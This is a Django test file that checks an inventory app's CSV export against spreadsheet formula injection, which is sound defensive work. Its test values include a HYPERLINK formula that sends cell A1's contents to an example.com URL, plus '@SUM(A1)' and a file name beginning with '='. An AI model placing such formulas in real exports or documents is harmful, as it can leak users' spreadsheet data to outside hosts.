"""Texts in the export that a spreadsheet would take for a formula."""

import csv
import io
import json
import shutil
import tempfile
import zipfile

from django.core.files.base import ContentFile
from django.test import TestCase, override_settings
from PIL import Image

from ..export_utils import generate_inventory_csv_export
from ..models import (
    ArticleAttachment,
    ArticleCategory,
    ArticleFieldValue,
    CategoryField,
    Inventory,
    InventoryEntry,
    Tag,
)

FORMULA = '=HYPERLINK("https://example.com/?"&A1,"open")'


class ExportFormulaTests(TestCase):
    def setUp(self):
        media_root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, media_root, ignore_errors=True)
        media_settings = override_settings(MEDIA_ROOT=media_root)
        media_settings.enable()
        self.addCleanup(media_settings.disable)
        self.inventory = Inventory.objects.create(name="Home")

    def _entry(self, name="Drill", **kwargs):
        return InventoryEntry.objects.create(inventory=self.inventory, type="article", name=name, **kwargs)

    def _export(self):
        archive = zipfile.ZipFile(generate_inventory_csv_export(self.inventory))
        self.addCleanup(archive.close)
        return archive

    def _rows(self, table, archive=None):
        content = (archive or self._export()).read(table).decode("utf-8-sig")
        return list(csv.DictReader(io.StringIO(content, newline="")))

    def test_every_table_defuses_texts(self):
        Inventory.objects.filter(pk=self.inventory.pk).update(name=FORMULA)
        self.inventory.refresh_from_db()
        category = ArticleCategory.objects.create(inventory=self.inventory, name=FORMULA)
        CategoryField.objects.create(inventory=self.inventory, category=category, key="size", label=FORMULA)
        entry = self._entry(FORMULA, description="@SUM(A1)", category=category)
        ArticleAttachment.objects.create(entry=entry, original_name="=1+1.txt", file=ContentFile(b"x", name="a.txt"))

        archive = self._export()

        self.assertEqual(self._rows("inventory.csv", archive)[0]["name"], f"'{FORMULA}")
        self.assertIn(f"'{FORMULA}", [row["name"] for row in self._rows("categories.csv", archive)])
        self.assertIn(f"'{FORMULA}", [row["label"] for row in self._rows("category_fields.csv", archive)])
        [row] = self._rows("entries.csv", archive)
        self.assertEqual((row["name"], row["description"]), (f"'{FORMULA}", "'@SUM(A1)"))
        self.assertEqual(self._rows("attachments.csv", archive)[0]["original_name"], "'=1+1.txt")

    def test_no_cell_of_any_table_starts_like_a_formula(self):
        entry = self._entry("-Drill", description="+1", identifier="=2+3")
        entry.tags.add(Tag.objects.create(inventory=self.inventory, name="=1"))

        archive = self._export()

        for table in archive.namelist():
            for row in self._rows(table, archive):
                for column, text in row.items():
                    with self.subTest(table=table, column=column):
                        self.assertFalse(text.lstrip().startswith(("=", "+", "-", "@")), text)

    def test_other_values_stay_as_they_are(self):
        entry = self._entry("3-pin plug")
        InventoryEntry.objects.filter(pk=entry.pk).update(quantity=-3)
        entry.refresh_from_db()
        ArticleAttachment.objects.create(entry=entry, original_name="manual.txt", file=ContentFile(b"1234", name="a.txt"))

        archive = self._export()

        [row] = self._rows("entries.csv", archive)
        self.assertEqual((row["name"], row["quantity"], row["description"], row["parent"]), ("3-pin plug", "-3", "", ""))
        self.assertEqual(row["uuid"], str(entry.uuid))
        self.assertEqual(row["created_at"][:10], entry.created_at.date().isoformat())
        [attachment] = self._rows("attachments.csv", archive)
        self.assertEqual((attachment["size"], attachment["is_image"]), ("4", "False"))
        self.assertEqual(self._rows("inventory.csv", archive)[0]["oidc_managed"], "False")

    def test_json_cells_stay_valid_and_unchanged(self):
        # They start with a bracket, so a spreadsheet shows them as text.
        entry = self._entry()
        entry.tags.add(Tag.objects.create(inventory=self.inventory, name="=1+1"))
        field = CategoryField.objects.create(
            inventory=self.inventory, key="note", label="Note", field_type="select", options=["-1", "+1"],
        )
        ArticleFieldValue.objects.create(entry=entry, field=field, value="=2+2")

        archive = self._export()

        [row] = self._rows("entries.csv", archive)
        self.assertEqual([tag["name"] for tag in json.loads(row["tag_details"])], ["=1+1"])
        self.assertIn("=2+2", [value["value"] for value in json.loads(row["field_values"])])
        [options] = [row["options"] for row in self._rows("category_fields.csv", archive) if row["key"] == "note"]
        self.assertEqual(json.loads(options), ["-1", "+1"])

    def test_archive_paths_still_name_the_files_in_the_archive(self):
        image = io.BytesIO()
        Image.new("RGB", (4, 4)).save(image, "PNG")
        self._entry(image=ContentFile(image.getvalue(), name="=image.png"))

        archive = self._export()

        [row] = self._rows("entries.csv", archive)
        self.assertTrue(row["image_archive_file"].startswith("files/"))
        self.assertIn(row["image_archive_file"], archive.namelist())

    def test_the_column_names_stay(self):
        header = self._export().read("attachments.csv").decode("utf-8-sig")

        self.assertEqual(header, "original_name,url,size,is_image,created_at\r\n")
